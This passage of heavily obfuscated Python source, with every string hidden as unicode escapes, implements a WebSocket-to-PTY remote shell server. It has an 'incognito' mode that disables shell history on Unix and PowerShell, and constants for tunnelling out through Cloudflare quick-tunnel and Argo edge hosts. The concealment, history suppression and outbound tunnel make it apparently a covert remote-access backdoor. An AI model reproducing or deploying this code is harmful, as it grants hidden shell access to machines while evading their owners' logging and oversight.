        O0_var_613(codecs.decode('\\u7ec8\\u7aef\\u4f1a\\u8bdd\\u5df2\\u5efa\\u7acb\\uff0c\\u7b49\\u5f85\\u63a5\\u53d7\\u8fde\\u63a5\\u002e\\u002e\\u002e', 'unicode_escape'))
        try:
            await O0_var_610.accept()
            O0_var_613(codecs.decode('\\u2705\\u0020\\u0057\\u0065\\u0062\\u0053\\u006f\\u0063\\u006b\\u0065\\u0074\\u0020\\u8fde\\u63a5\\u5df2\\u63a5\\u53d7', 'unicode_escape'))
            if self.use_noise:
                await self._do_noise_handshake(O0_var_610, O0_var_613)
            else:
                O0_var_613(codecs.decode('\\u26a1\\u0020\\u8d70\\u0020\\u0048\\u0054\\u0054\\u0050\\u0053\\u0020\\u660e\\u6587\\u964d\\u7ea7\\u901a\\u9053\\uff0c\\u8df3\\u8fc7\\u0020\\u004e\\u006f\\u0069\\u0073\\u0065\\u0020\\u63e1\\u624b\\u3002', 'unicode_escape'))
            await self._run_terminal(O0_var_610, O0_var_611, O0_var_613)
        except WebSocketDisconnect:
            O0_var_613(codecs.decode('\\U0001f50c\\u0020\\u5ba2\\u6237\\u7aef\\u4e3b\\u52a8\\u65ad\\u5f00\\u8fde\\u63a5', 'unicode_escape'))
        except Exception as e:
            O0_var_613(codecs.decode('\\u274c\\u0020\\u7ec8\\u7aef\\u4f1a\\u8bdd\\u5f02\\u5e38\\u003a\\u0020', 'unicode_escape') + str(type(e).__name__) + codecs.decode('\\u0020\\u002d\\u0020', 'unicode_escape') + str(e))
        finally:
            await self.cleanup()
            O0_var_613(codecs.decode('\\u2705\\u0020\\u8d44\\u6e90\\u6e05\\u7406\\u5b8c\\u6bd5\\u003a\\u0020', 'unicode_escape') + str(O0_var_611))

    @staticmethod
    def get_available_shell():
        if _IS_WINDOWS:
            return _windows_default_shell()
        for O0_var_614 in [codecs.decode('\\u0062\\u0061\\u0073\\u0068', 'unicode_escape'), codecs.decode('\\u007a\\u0073\\u0068', 'unicode_escape'), codecs.decode('\\u0061\\u0073\\u0068', 'unicode_escape')]:
            O0_var_615 = shutil.which(O0_var_614)
            if O0_var_615:
                return O0_var_615
        O0_var_616 = os.environ.get(codecs.decode('\\u0053\\u0048\\u0045\\u004c\\u004c', 'unicode_escape'))
        if O0_var_616 and os.path.exists(O0_var_616) and os.access(O0_var_616, os.X_OK):
            return O0_var_616
        return shutil.which(codecs.decode('\\u0073\\u0068', 'unicode_escape')) or codecs.decode('\\u002f\\u0062\\u0069\\u006e\\u002f\\u0073\\u0068', 'unicode_escape')

    @staticmethod
    def _normalize_shell_name(shell_path: str) -> str:
        O0_var_617 = os.path.basename(shell_path or codecs.decode('', 'unicode_escape')).strip()
        if O0_var_617.lower().endswith(codecs.decode('\\u002e\\u0065\\u0078\\u0065', 'unicode_escape')):
            O0_var_617 = O0_var_617[:-4]
        return (O0_var_617 or codecs.decode('\\u0073\\u0068', 'unicode_escape')).lower()

    @staticmethod
    def _incognito_native_applied(shell_path: str) -> bool:
        if _IS_WINDOWS:
            return os.path.basename(shell_path or codecs.decode('', 'unicode_escape')).lower() in (codecs.decode('\\u0070\\u006f\\u0077\\u0065\\u0072\\u0073\\u0068\\u0065\\u006c\\u006c\\u002e\\u0065\\u0078\\u0065', 'unicode_escape'), codecs.decode('\\u0063\\u006d\\u0064\\u002e\\u0065\\u0078\\u0065', 'unicode_escape'))
        return True

    async def _send_welcome(self, O0_var_618: WebSocket, O0_var_619: str):
        if not self.meta_requested:
            return
        O0_var_620 = json.dumps({codecs.decode('\\u0074\\u0079\\u0070\\u0065', 'unicode_escape'): codecs.decode('\\u0077\\u0065\\u006c\\u0063\\u006f\\u006d\\u0065', 'unicode_escape'), codecs.decode('\\u0073\\u0068\\u0065\\u006c\\u006c', 'unicode_escape'): self._normalize_shell_name(O0_var_619), codecs.decode('\\u0070\\u0061\\u0074\\u0068', 'unicode_escape'): O0_var_619, codecs.decode('\\u0069\\u006e\\u0063\\u006f\\u0067\\u006e\\u0069\\u0074\\u006f', 'unicode_escape'): bool(self.incognito_requested and self._incognito_native_applied(O0_var_619))}).encode(codecs.decode('\\u0075\\u0074\\u0066\\u002d\\u0038', 'unicode_escape'))
        await self._send_ws_bytes(O0_var_618, O0_var_620)

    def set_pty_size(self, O0_var_621: int, O0_var_622: int):
        O0_var_623 = getattr(self, codecs.decode('\\u0074\\u0065\\u0072\\u006d\\u0069\\u006e\\u0061\\u006c', 'unicode_escape'), None)
        if O0_var_623 is not None:
            O0_var_623.set_size(O0_var_621, O0_var_622)
            return
        if self.master_fd is not None:
            try:
                O0_var_624 = struct.pack(codecs.decode('\\u0048\\u0048\\u0048\\u0048', 'unicode_escape'), O0_var_621, O0_var_622, 0, 0)
                fcntl.ioctl(self.master_fd, termios.TIOCSWINSZ, O0_var_624)
            except Exception as e:
                Logger.warning(codecs.decode('\\u8bbe\\u7f6e\\u0020\\u0050\\u0054\\u0059\\u0020\\u5c3a\\u5bf8\\u5931\\u8d25\\u003a\\u0020', 'unicode_escape') + str(e))

    async def _run_terminal(self, O0_var_625: WebSocket, O0_var_626: str, O0_var_627):
        self.master_fd = None
        self.slave_fd = None
        try:
            O0_var_628 = os.environ.copy()
            O0_var_628.pop(codecs.decode('\\u0050\\u0052\\u004f\\u004d\\u0050\\u0054\\u005f\\u0043\\u004f\\u004d\\u004d\\u0041\\u004e\\u0044', 'unicode_escape'), None)
            O0_var_628.setdefault(codecs.decode('\\u0054\\u0045\\u0052\\u004d', 'unicode_escape'), codecs.decode('\\u0078\\u0074\\u0065\\u0072\\u006d\\u002d\\u0032\\u0035\\u0036\\u0063\\u006f\\u006c\\u006f\\u0072', 'unicode_escape'))
            if codecs.decode('\\u004c\\u0041\\u004e\\u0047', 'unicode_escape') not in O0_var_628:
                O0_var_628[codecs.decode('\\u004c\\u0041\\u004e\\u0047', 'unicode_escape')] = codecs.decode('\\u0043\\u002e\\u0055\\u0054\\u0046\\u002d\\u0038', 'unicode_escape')
            if _IS_WINDOWS:
                await self._run_terminal_windows(O0_var_625, O0_var_626, O0_var_627, O0_var_628)
                return
            if self.incognito_requested:
                O0_var_628[codecs.decode('\\u0048\\u0049\\u0053\\u0054\\u0046\\u0049\\u004c\\u0045', 'unicode_escape')] = codecs.decode('\\u002f\\u0064\\u0065\\u0076\\u002f\\u006e\\u0075\\u006c\\u006c', 'unicode_escape')
            self.master_fd, self.slave_fd = pty.openpty()
            self.set_pty_size(24, 80)
            O0_var_629 = self.get_available_shell()
            O0_var_627(codecs.decode('\\U0001f41a\\u0020\\u4f7f\\u7528\\u0020\\u0053\\u0068\\u0065\\u006c\\u006c\\u0020\\u8def\\u5f84\\u003a\\u0020', 'unicode_escape') + str(O0_var_629))

            def pty_preexec():
                import termios, fcntl
                os.setsid()
                try:
                    fcntl.ioctl(0, termios.TIOCSCTTY, 0)
                except Exception:
                    pass
            self.process = await asyncio.create_subprocess_exec(O0_var_629, stdin=self.slave_fd, stdout=self.slave_fd, stderr=self.slave_fd, env=O0_var_628, preexec_fn=pty_preexec)
            O0_var_627(codecs.decode('\\U0001f680\\u0020\\u7ec8\\u7aef\\u8fdb\\u7a0b\\u5df2\\u542f\\u52a8\\u0020\\u0028\\u0050\\u0049\\u0044\\u003a\\u0020', 'unicode_escape') + str(self.process.pid) + codecs.decode('\\u0029', 'unicode_escape'))
            await self._send_welcome(O0_var_625, O0_var_629)
            if self.slave_fd is not None:
                os.close(self.slave_fd)
                self.slave_fd = None
            O0_var_630 = fcntl.fcntl(self.master_fd, fcntl.F_GETFL)
            fcntl.fcntl(self.master_fd, fcntl.F_SETFL, O0_var_630 | os.O_NONBLOCK)
            O0_var_631 = [asyncio.create_task(self._handle_pty_output(O0_var_625, self.master_fd, O0_var_627)), asyncio.create_task(self._handle_websocket_input(O0_var_625, self.master_fd, O0_var_627)), asyncio.create_task(self._monitor_process(self.process, O0_var_627))]
            O0_var_632, O0_var_633 = await asyncio.wait(O0_var_631, return_when=asyncio.FIRST_COMPLETED)
            for O0_var_634 in O0_var_633:
                O0_var_634.cancel()
            try:
                await O0_var_625.close(code=1000, reason=codecs.decode('\\u0054\\u0065\\u0072\\u006d\\u0069\\u006e\\u0061\\u006c\\u0020\\u0065\\u0078\\u0069\\u0074\\u0065\\u0064\\u0020\\u006e\\u006f\\u0072\\u006d\\u0061\\u006c\\u006c\\u0079', 'unicode_escape'))
            except Exception:
                pass
        except Exception as e:
            O0_var_627(codecs.decode('\\U0001f4a5\\u0020\\u542f\\u52a8\\u7ec8\\u7aef\\u5931\\u8d25\\u003a\\u0020', 'unicode_escape') + str(type(e).__name__) + codecs.decode('\\u0020\\u002d\\u0020', 'unicode_escape') + str(str(e)))
            await self.cleanup()
            raise

    async def _run_terminal_windows(self, O0_var_635: WebSocket, O0_var_636: str, O0_var_637, env: dict):
        try:
            O0_var_638 = self.get_available_shell()
            O0_var_637(codecs.decode('\\U0001f41a\\u0020\\u4f7f\\u7528\\u0020\\u0053\\u0068\\u0065\\u006c\\u006c\\u0020\\u8def\\u5f84\\u003a\\u0020', 'unicode_escape') + str(O0_var_638))
            O0_var_639 = []
            if self.incognito_requested and os.path.basename(O0_var_638).lower() == codecs.decode('\\u0070\\u006f\\u0077\\u0065\\u0072\\u0073\\u0068\\u0065\\u006c\\u006c\\u002e\\u0065\\u0078\\u0065', 'unicode_escape'):
                O0_var_639 = [codecs.decode('\\u002d\\u004e\\u006f\\u0045\\u0078\\u0069\\u0074', 'unicode_escape'), codecs.decode('\\u002d\\u0043\\u006f\\u006d\\u006d\\u0061\\u006e\\u0064', 'unicode_escape'), codecs.decode('\\u0053\\u0065\\u0074\\u002d\\u0050\\u0053\\u0052\\u0065\\u0061\\u0064\\u004c\\u0069\\u006e\\u0065\\u004f\\u0070\\u0074\\u0069\\u006f\\u006e\\u0020\\u002d\\u0048\\u0069\\u0073\\u0074\\u006f\\u0072\\u0079\\u0053\\u0061\\u0076\\u0065\\u0053\\u0074\\u0079\\u006c\\u0065\\u0020\\u0053\\u0061\\u0076\\u0065\\u004e\\u006f\\u0074\\u0068\\u0069\\u006e\\u0067', 'unicode_escape')]
            O0_var_640 = _resolve_safe_cwd()
            O0_var_641 = _create_windows_backend(O0_var_638, env, 24, 80, O0_var_640, O0_var_639)
            O0_var_641.start()
            self.terminal = O0_var_641
            self.process = None
            O0_var_637(codecs.decode('\\U0001f680\\u0020\\u7ec8\\u7aef\\u8fdb\\u7a0b\\u5df2\\u542f\\u52a8\\u0020\\u0028\\u0050\\u0049\\u0044\\u003a\\u0020', 'unicode_escape') + str(O0_var_641.pid) + codecs.decode('\\u0029', 'unicode_escape'))
            await self._send_welcome(O0_var_635, O0_var_638)
            O0_var_642 = [asyncio.create_task(self._handle_windows_output(O0_var_635, O0_var_641, O0_var_637)), asyncio.create_task(self._handle_websocket_input(O0_var_635, O0_var_641, O0_var_637))]
            O0_var_643, O0_var_644 = await asyncio.wait(O0_var_642, return_when=asyncio.FIRST_COMPLETED)
            for O0_var_645 in O0_var_644:
                O0_var_645.cancel()
            try:
                await O0_var_635.close(code=1000, reason=codecs.decode('\\u0054\\u0065\\u0072\\u006d\\u0069\\u006e\\u0061\\u006c\\u0020\\u0065\\u0078\\u0069\\u0074\\u0065\\u0064\\u0020\\u006e\\u006f\\u0072\\u006d\\u0061\\u006c\\u006c\\u0079', 'unicode_escape'))
            except Exception:
                pass
        except Exception as e:
            O0_var_637(codecs.decode('\\U0001f4a5\\u0020\\u542f\\u52a8\\u7ec8\\u7aef\\u5931\\u8d25\\u003a\\u0020', 'unicode_escape') + str(type(e).__name__) + codecs.decode('\\u0020\\u002d\\u0020', 'unicode_escape') + str(str(e)))
            await self.cleanup()
            raise

    @staticmethod
    def _write_terminal(target, data: bytes):
        if isinstance(target, int):
            os.write(target, data)
        else:
            target.write(data)

    async def _send_ws_bytes(self, O0_var_646: WebSocket, data: bytes):
        O0_var_647 = getattr(self, codecs.decode('\\u005f\\u0077\\u0073\\u005f\\u0073\\u0065\\u006e\\u0064\\u005f\\u006c\\u006f\\u0063\\u006b', 'unicode_escape'), None)
        if O0_var_647 is None:
            O0_var_647 = self._ws_send_lock = asyncio.Lock()
        async with O0_var_647:
            if self.use_noise:
                data = self.cipher.encrypt(data)
            await O0_var_646.send_bytes(data)

    async def _handle_windows_output(self, O0_var_648: WebSocket, O0_var_649, O0_var_650):
        O0_var_651 = asyncio.get_running_loop()
        O0_var_652 = asyncio.Queue()
        O0_var_653 = threading.Event()

        def reader():
            while not O0_var_653.is_set():
                try:
                    O0_var_654 = O0_var_649.read(8192)
                except OSError:
                    break
                if O0_var_654 is None:
                    time.sleep(0.01)
                    continue
                if not O0_var_654:
                    break
                O0_var_651.call_soon_threadsafe(O0_var_652.put_nowait, O0_var_654)
            O0_var_651.call_soon_threadsafe(O0_var_652.put_nowait, None)
        O0_var_655 = threading.Thread(target=reader, daemon=True, name=codecs.decode('\\u0063\\u006f\\u006e\\u0070\\u0074\\u0079\\u002d\\u0072\\u0065\\u0061\\u0064\\u0065\\u0072\\u002d', 'unicode_escape') + str(self.request_id))
        O0_var_655.start()
        try:
            while True:
                O0_var_656 = await O0_var_652.get()
                if O0_var_656 is None:
                    break
                await self._send_ws_bytes(O0_var_648, O0_var_656)
        except (WebSocketDisconnect, ConnectionResetError, OSError):
            pass
        finally:
            O0_var_653.set()
            O0_var_650(codecs.decode('\\U0001f50c\\u0020\\u0057\\u0069\\u006e\\u0064\\u006f\\u0077\\u0073\\u0020\\u7ec8\\u7aef\\u8f93\\u51fa\\u5faa\\u73af\\u7ed3\\u675f', 'unicode_escape'))

    async def _handle_pty_output(self, O0_var_657: WebSocket, O0_var_658: int, O0_var_659):
        try:
            while True:
                if O0_var_658 is None:
                    break
                O0_var_660, O0_var_661, O0_var_661 = select.select([O0_var_658], [], [], 0.1)
                if O0_var_658 in O0_var_660:
                    try:
                        O0_var_662 = os.read(O0_var_658, 8192)
                        if not O0_var_662:
                            break
                        await self._send_ws_bytes(O0_var_657, O0_var_662)
                    except BlockingIOError:
                        await asyncio.sleep(0.01)
                    except OSError as e:
                        if e.errno == 5:
                            break
                        raise
                else:
                    await asyncio.sleep(0.01)
        except (OSError, WebSocketDisconnect, ConnectionResetError):
            pass

    async def _handle_websocket_input(self, O0_var_663: WebSocket, O0_var_664: int, O0_var_665):
        try:
            async for O0_var_666 in O0_var_663.iter_bytes():
                if O0_var_664 is None:
                    break
                if self.use_noise:
                    try:
                        O0_var_667 = self.cipher.decrypt(O0_var_666)
                    except Exception as e:
                        O0_var_665(codecs.decode('\\u26a0\\ufe0f\\u0020\\u89e3\\u5bc6\\u5931\\u8d25\\uff0c\\u6536\\u5230\\u975e\\u6cd5\\u5305\\u003a\\u0020', 'unicode_escape') + str(e))
                        break
                else:
                    O0_var_667 = O0_var_666
                try:
                    O0_var_668 = O0_var_667.decode(codecs.decode('\\u0075\\u0074\\u0066\\u002d\\u0038', 'unicode_escape'))
                    if O0_var_668.strip().startswith(codecs.decode('\\u007b', 'unicode_escape')):
                        O0_var_669 = json.loads(O0_var_668)
                        O0_var_670 = O0_var_669.get(codecs.decode('\\u0074\\u0079\\u0070\\u0065', 'unicode_escape'))
                        if O0_var_670 == codecs.decode('\\u0068\\u0065\\u0061\\u0072\\u0074\\u0062\\u0065\\u0061\\u0074', 'unicode_escape'):
                            O0_var_671 = json.dumps({codecs.decode('\\u0074\\u0079\\u0070\\u0065', 'unicode_escape'): codecs.decode('\\u0068\\u0065\\u0061\\u0072\\u0074\\u0062\\u0065\\u0061\\u0074', 'unicode_escape')}).encode()
                            await self._send_ws_bytes(O0_var_663, O0_var_671)
                            continue
                        if O0_var_670 == codecs.decode('\\u0072\\u0065\\u0073\\u0069\\u007a\\u0065', 'unicode_escape'):
                            O0_var_672, O0_var_673 = (O0_var_669.get(codecs.decode('\\u0072\\u006f\\u0077\\u0073', 'unicode_escape'), 24), O0_var_669.get(codecs.decode('\\u0063\\u006f\\u006c\\u0073', 'unicode_escape'), 80))
                            self.set_pty_size(O0_var_672, O0_var_673)
                            continue
                        if O0_var_670 == codecs.decode('\\u0069\\u006e\\u0070\\u0075\\u0074', 'unicode_escape') and codecs.decode('\\u0064\\u0061\\u0074\\u0061', 'unicode_escape') in O0_var_669:
                            O0_var_674 = O0_var_669[codecs.decode('\\u0064\\u0061\\u0074\\u0061', 'unicode_escape')]
                            if O0_var_669.get(codecs.decode('\\u0065\\u006e\\u0063\\u006f\\u0064\\u0069\\u006e\\u0067', 'unicode_escape')) == codecs.decode('\\u0062\\u0061\\u0073\\u0065\\u0036\\u0034', 'unicode_escape'):
                                O0_var_675 = base64.b64decode(O0_var_674)
                            else:
                                O0_var_675 = O0_var_674.encode(codecs.decode('\\u0075\\u0074\\u0066\\u002d\\u0038', 'unicode_escape'))
                            self._write_terminal(O0_var_664, O0_var_675)
                            continue
                except (UnicodeDecodeError, json.JSONDecodeError):
                    pass
                self._write_terminal(O0_var_664, O0_var_667)
        except WebSocketDisconnect:
            O0_var_665(codecs.decode('\\U0001f50c\\u0020\\u5ba2\\u6237\\u7aef\\u65ad\\u5f00\\uff0c\\u505c\\u6b62\\u63a5\\u6536\\u8f93\\u5165', 'unicode_escape'))
        except OSError:
            pass

    async def _monitor_process(self, O0_var_676, O0_var_677):
        try:
            await O0_var_676.wait()
        except Exception:
            pass
QUICK_SERVICE = codecs.decode('\\u0068\\u0074\\u0074\\u0070\\u0073\\u003a\\u002f\\u002f\\u0061\\u0070\\u0069\\u002e\\u0074\\u0072\\u0079\\u0063\\u006c\\u006f\\u0075\\u0064\\u0066\\u006c\\u0061\\u0072\\u0065\\u002e\\u0063\\u006f\\u006d', 'unicode_escape')

def _edge_hosts():
    O0_var_678 = [O0_var_679.strip() for O0_var_679 in os.getenv(codecs.decode('\\u004b\\u0049\\u0053\\u0041\\u004d\\u0041\\u005f\\u0045\\u0044\\u0047\\u0045\\u005f\\u0048\\u004f\\u0053\\u0054\\u0053', 'unicode_escape'), codecs.decode('', 'unicode_escape')).split(codecs.decode('\\u002c', 'unicode_escape')) if O0_var_679.strip()]
    return tuple(O0_var_678) if O0_var_678 else (codecs.decode('\\u0072\\u0065\\u0067\\u0069\\u006f\\u006e\\u0031\\u002e\\u0076\\u0032\\u002e\\u0061\\u0072\\u0067\\u006f\\u0074\\u0075\\u006e\\u006e\\u0065\\u006c\\u002e\\u0063\\u006f\\u006d', 'unicode_escape'), codecs.decode('\\u0072\\u0065\\u0067\\u0069\\u006f\\u006e\\u0032\\u002e\\u0076\\u0032\\u002e\\u0061\\u0072\\u0067\\u006f\\u0074\\u0075\\u006e\\u006e\\u0065\\u006c\\u002e\\u0063\\u006f\\u006d', 'unicode_escape'))
EDGE_HOSTS = _edge_hosts()
EDGE_PORT = 7844
CONTROL_HEADER = codecs.decode('\\u0063\\u0066\\u002d\\u0063\\u006c\\u006f\\u0075\\u0064\\u0066\\u006c\\u0061\\u0072\\u0065\\u0064\\u002d\\u0070\\u0072\\u006f\\u0078\\u0079\\u002d\\u0063\\u006f\\u006e\\u006e\\u0065\\u0063\\u0074\\u0069\\u006f\\u006e\\u002d\\u0075\\u0070\\u0067\\u0072\\u0061\\u0064\\u0065', 'unicode_escape')
CONTROL_STREAM = codecs.decode('\\u0063\\u006f\\u006e\\u0074\\u0072\\u006f\\u006c\\u002d\\u0073\\u0074\\u0072\\u0065\\u0061\\u006d', 'unicode_escape')
UPDATE_CONFIGURATION = codecs.decode('\\u0075\\u0070\\u0064\\u0061\\u0074\\u0065\\u002d\\u0063\\u006f\\u006e\\u0066\\u0069\\u0067\\u0075\\u0072\\u0061\\u0074\\u0069\\u006f\\u006e', 'unicode_escape')
MAX_FRAME_SIZE = 16384

def _argo_env_int(name, O0_var_680, O0_var_681):
    try:
        O0_var_682 = int(os.getenv(name, codecs.decode('', 'unicode_escape')).strip())
    except ValueError:
        return O0_var_680
    if O0_var_682 < O0_var_681:
        return O0_var_680
    return O0_var_682
ARGO_REREGISTER_AFTER = _argo_env_int(codecs.decode('\\u004b\\u0049\\u0053\\u0041\\u004d\\u0041\\u005f\\u0041\\u0052\\u0047\\u004f\\u005f\\u0052\\u0045\\u0052\\u0045\\u0047\\u0049\\u0053\\u0054\\u0045\\u0052\\u005f\\u0041\\u0046\\u0054\\u0045\\u0052', 'unicode_escape'), 5, 2)
ARGO_REREGISTER_RETRY_SECONDS = 30.0
ARGO_RETRY_BASE_SECONDS = float(_argo_env_int(codecs.decode('\\u004b\\u0049\\u0053\\u0041\\u004d\\u0041\\u005f\\u0041\\u0052\\u0047\\u004f\\u005f\\u0052\\u0045\\u0054\\u0052\\u0059\\u005f\\u0042\\u0041\\u0053\\u0045\\u005f\\u0053\\u0045\\u0043\\u004f\\u004e\\u0044\\u0053', 'unicode_escape'), 2, 1))
ARGO_RETRY_MAX_SECONDS = float(_argo_env_int(codecs.decode('\\u004b\\u0049\\u0053\\u0041\\u004d\\u0041\\u005f\\u0041\\u0052\\u0047\\u004f\\u005f\\u0052\\u0045\\u0054\\u0052\\u0059\\u005f\\u004d\\u0041\\u0058\\u005f\\u0053\\u0045\\u0043\\u004f\\u004e\\u0044\\u0053', 'unicode_escape'), 300, 60))

def _argo_backoff_seconds(O0_var_683):
    if O0_var_683 <= 0:
        return ARGO_RETRY_BASE_SECONDS
    O0_var_684 = min(O0_var_683 - 1, 10)
    return min(ARGO_RETRY_BASE_SECONDS * 2 ** O0_var_684, ARGO_RETRY_MAX_SECONDS)

def _argo_truncate_error(message, limit=300):
    if message is None:
        return None
    return str(message)[:limit]

def _argo_iso(O0_var_685):
    if O0_var_685 is None:
        return None
    return datetime.fromtimestamp(O0_var_685, timezone.utc).isoformat().replace(codecs.decode('\\u002b\\u0030\\u0030\\u003a\\u0030\\u0030', 'unicode_escape'), codecs.decode('\\u005a', 'unicode_escape'))

def _argo_idle_timeout():
    O0_var_686 = os.getenv(codecs.decode('\\u004b\\u0049\\u0053\\u0041\\u004d\\u0041\\u005f\\u0041\\u0052\\u0047\\u004f\\u005f\\u0049\\u0044\\u004c\\u0045\\u005f\\u0054\\u0049\\u004d\\u0045\\u004f\\u0055\\u0054', 'unicode_escape'), codecs.decode('', 'unicode_escape')).strip()
    if O0_var_686 == codecs.decode('\\u0030', 'unicode_escape'):
        return 0
    try:
        O0_var_687 = int(O0_var_686)
    except ValueError:
        return 300
    return O0_var_687 if O0_var_687 >= 10 else 300
ARGO_IDLE_TIMEOUT = _argo_idle_timeout()
STATIC_TABLE = ((codecs.decode('\\u003a\\u0061\\u0075\\u0074\\u0068\\u006f\\u0072\\u0069\\u0074\\u0079', 'unicode_escape'), codecs.decode('', 'unicode_escape')), (codecs.decode('\\u003a\\u006d\\u0065\\u0074\\u0068\\u006f\\u0064', 'unicode_escape'), codecs.decode('\\u0047\\u0045\\u0054', 'unicode_escape')), (codecs.decode('\\u003a\\u006d\\u0065\\u0074\\u0068\\u006f\\u0064', 'unicode_escape'), codecs.decode('\\u0050\\u004f\\u0053\\u0054', 'unicode_escape')), (codecs.decode('\\u003a\\u0070\\u0061\\u0074\\u0068', 'unicode_escape'), codecs.decode('\\u002f', 'unicode_escape')), (codecs.decode('\\u003a\\u0070\\u0061\\u0074\\u0068', 'unicode_escape'), codecs.decode('\\u002f\\u0069\\u006e\\u0064\\u0065\\u0078\\u002e\\u0068\\u0074\\u006d\\u006c', 'unicode_escape')), (codecs.decode('\\u003a\\u0073\\u0063\\u0068\\u0065\\u006d\\u0065', 'unicode_escape'), codecs.decode('\\u0068\\u0074\\u0074\\u0070', 'unicode_escape')), (codecs.decode('\\u003a\\u0073\\u0063\\u0068\\u0065\\u006d\\u0065', 'unicode_escape'), codecs.decode('\\u0068\\u0074\\u0074\\u0070\\u0073', 'unicode_escape')), (codecs.decode('\\u003a\\u0073\\u0074\\u0061\\u0074\\u0075\\u0073', 'unicode_escape'), codecs.decode('\\u0032\\u0030\\u0030', 'unicode_escape')), (codecs.decode('\\u003a\\u0073\\u0074\\u0061\\u0074\\u0075\\u0073', 'unicode_escape'), codecs.decode('\\u0032\\u0030\\u0034', 'unicode_escape')), (codecs.decode('\\u003a\\u0073\\u0074\\u0061\\u0074\\u0075\\u0073', 'unicode_escape'), codecs.decode('\\u0032\\u0030\\u0036', 'unicode_escape')), (codecs.decode('\\u003a\\u0073\\u0074\\u0061\\u0074\\u0075\\u0073', 'unicode_escape'), codecs.decode('\\u0033\\u0030\\u0034', 'unicode_escape')), (codecs.decode('\\u003a\\u0073\\u0074\\u0061\\u0074\\u0075\\u0073', 'unicode_escape'), codecs.decode('\\u0034\\u0030\\u0030', 'unicode_escape')), (codecs.decode('\\u003a\\u0073\\u0074\\u0061\\u0074\\u0075\\u0073', 'unicode_escape'), codecs.decode('\\u0034\\u0030\\u0034', 'unicode_escape')), (codecs.decode('\\u003a\\u0073\\u0074\\u0061\\u0074\\u0075\\u0073', 'unicode_escape'), codecs.decode('\\u0035\\u0030\\u0030', 'unicode_escape')), (codecs.decode('\\u0061\\u0063\\u0063\\u0065\\u0070\\u0074\\u002d\\u0063\\u0068\\u0061\\u0072\\u0073\\u0065\\u0074', 'unicode_escape'), codecs.decode('', 'unicode_escape')), (codecs.decode('\\u0061\\u0063\\u0063\\u0065\\u0070\\u0074\\u002d\\u0065\\u006e\\u0063\\u006f\\u0064\\u0069\\u006e\\u0067', 'unicode_escape'), codecs.decode('\\u0067\\u007a\\u0069\\u0070\\u002c\\u0020\\u0064\\u0065\\u0066\\u006c\\u0061\\u0074\\u0065', 'unicode_escape')), (codecs.decode('\\u0061\\u0063\\u0063\\u0065\\u0070\\u0074\\u002d\\u006c\\u0061\\u006e\\u0067\\u0075\\u0061\\u0067\\u0065', 'unicode_escape'), codecs.decode('', 'unicode_escape')), (codecs.decode('\\u0061\\u0063\\u0063\\u0065\\u0070\\u0074\\u002d\\u0072\\u0061\\u006e\\u0067\\u0065\\u0073', 'unicode_escape'), codecs.decode('', 'unicode_escape')), (codecs.decode('\\u0061\\u0063\\u0063\\u0065\\u0070\\u0074', 'unicode_escape'), codecs.decode('', 'unicode_escape')), (codecs.decode('\\u0061\\u0063\\u0063\\u0065\\u0073\\u0073\\u002d\\u0063\\u006f\\u006e\\u0074\\u0072\\u006f\\u006c\\u002d\\u0061\\u006c\\u006c\\u006f\\u0077\\u002d\\u006f\\u0072\\u0069\\u0067\\u0069\\u006e', 'unicode_escape'), codecs.decode('', 'unicode_escape')), (codecs.decode('\\u0061\\u0067\\u0065', 'unicode_escape'), codecs.decode('', 'unicode_escape')), (codecs.decode('\\u0061\\u006c\\u006c\\u006f\\u0077', 'unicode_escape'), codecs.decode('', 'unicode_escape')), (codecs.decode('\\u0061\\u0075\\u0074\\u0068\\u006f\\u0072\\u0069\\u007a\\u0061\\u0074\\u0069\\u006f\\u006e', 'unicode_escape'), codecs.decode('', 'unicode_escape')), (codecs.decode('\\u0063\\u0061\\u0063\\u0068\\u0065\\u002d\\u0063\\u006f\\u006e\\u0074\\u0072\\u006f\\u006c', 'unicode_escape'), codecs.decode('', 'unicode_escape')), (codecs.decode('\\u0063\\u006f\\u006e\\u0074\\u0065\\u006e\\u0074\\u002d\\u0064\\u0069\\u0073\\u0070\\u006f\\u0073\\u0069\\u0074\\u0069\\u006f\\u006e', 'unicode_escape'), codecs.decode('', 'unicode_escape')), (codecs.decode('\\u0063\\u006f\\u006e\\u0074\\u0065\\u006e\\u0074\\u002d\\u0065\\u006e\\u0063\\u006f\\u0064\\u0069\\u006e\\u0067', 'unicode_escape'), codecs.decode('', 'unicode_escape')), (codecs.decode('\\u0063\\u006f\\u006e\\u0074\\u0065\\u006e\\u0074\\u002d\\u006c\\u0061\\u006e\\u0067\\u0075\\u0061\\u0067\\u0065', 'unicode_escape'), codecs.decode('', 'unicode_escape')), (codecs.decode('\\u0063\\u006f\\u006e\\u0074\\u0065\\u006e\\u0074\\u002d\\u006c\\u0065\\u006e\\u0067\\u0074\\u0068', 'unicode_escape'), codecs.decode('', 'unicode_escape')), (codecs.decode('\\u0063\\u006f\\u006e\\u0074\\u0065\\u006e\\u0074\\u002d\\u006c\\u006f\\u0063\\u0061\\u0074\\u0069\\u006f\\u006e', 'unicode_escape'), codecs.decode('', 'unicode_escape')), (codecs.decode('\\u0063\\u006f\\u006e\\u0074\\u0065\\u006e\\u0074\\u002d\\u0072\\u0061\\u006e\\u0067\\u0065', 'unicode_escape'), codecs.decode('', 'unicode_escape')), (codecs.decode('\\u0063\\u006f\\u006e\\u0074\\u0065\\u006e\\u0074\\u002d\\u0074\\u0079\\u0070\\u0065', 'unicode_escape'), codecs.decode('', 'unicode_escape')), (codecs.decode('\\u0063\\u006f\\u006f\\u006b\\u0069\\u0065', 'unicode_escape'), codecs.decode('', 'unicode_escape')), (codecs.decode('\\u0064\\u0061\\u0074\\u0065', 'unicode_escape'), codecs.decode('', 'unicode_escape')), (codecs.decode('\\u0065\\u0074\\u0061\\u0067', 'unicode_escape'), codecs.decode('', 'unicode_escape')), (codecs.decode('\\u0065\\u0078\\u0070\\u0065\\u0063\\u0074', 'unicode_escape'), codecs.decode('', 'unicode_escape')), (codecs.decode('\\u0065\\u0078\\u0070\\u0069\\u0072\\u0065\\u0073', 'unicode_escape'), codecs.decode('', 'unicode_escape')), (codecs.decode('\\u0066\\u0072\\u006f\\u006d', 'unicode_escape'), codecs.decode('', 'unicode_escape')), (codecs.decode('\\u0068\\u006f\\u0073\\u0074', 'unicode_escape'), codecs.decode('', 'unicode_escape')), (codecs.decode('\\u0069\\u0066\\u002d\\u006d\\u0061\\u0074\\u0063\\u0068', 'unicode_escape'), codecs.decode('', 'unicode_escape')), 